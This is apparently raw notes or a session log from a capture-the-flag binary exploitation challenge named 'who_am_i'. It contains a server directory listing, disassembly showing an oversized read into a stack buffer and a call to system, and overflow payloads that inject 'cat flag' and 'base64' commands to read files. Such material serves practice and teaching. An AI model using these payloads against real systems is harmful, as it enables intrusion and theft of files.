2 1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF1
1

bin
boot
deploy.sh
dev
etc
flag
home
lib
lib32
lib64
libx32
media
mnt
opt
proc
revenge_of_who_am_i
root
run
run_instance.sh
run_socat.sh
sbin
srv
sys
tmp
usr
var
who_am_i

var_48= dword ptr -48h
var_41= dword ptr -41h
var_3D= dword ptr -3Dh
var_39= dword ptr -39h
var_35= dword ptr -35h
var_31= dword ptr -31h
var_2D= dword ptr -2Dh
var_29= dword ptr -29h
var_25= dword ptr -25h
var_21= dword ptr -21h
var_1D= dword ptr -1Dh
var_19= dword ptr -19h
var_15= dword ptr -15h
var_11= word ptr -11h
var_F= dword ptr -0Fh
var_B= word ptr -0Bh
var_9= byte ptr -9

loc_8049311:
sub     esp, 0Ch
lea     eax, [ebp+var_F]
push    eax
call    _system
add     esp, 10h
jmp     short loc_8049378

loc_8049322:
sub     esp, 4
push    50h ; 'P'
lea     eax, [ebp+var_41]
push    eax
push    0
call    _read
add     esp, 10h
sub     esp, 8
lea     eax, [ebp+var_41]
push    eax
lea     eax, (aHelloS - 804C000h)[ebx] ; "Hello, %s\n"
push    eax
call    _printf
add     esp, 10h
jmp     short loc_8049378

2 1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF12cat flag
2 1234567890ABCDEF1234567890ABCDEF1234567890ABCDEF12base64 revenge_of_who_am_i 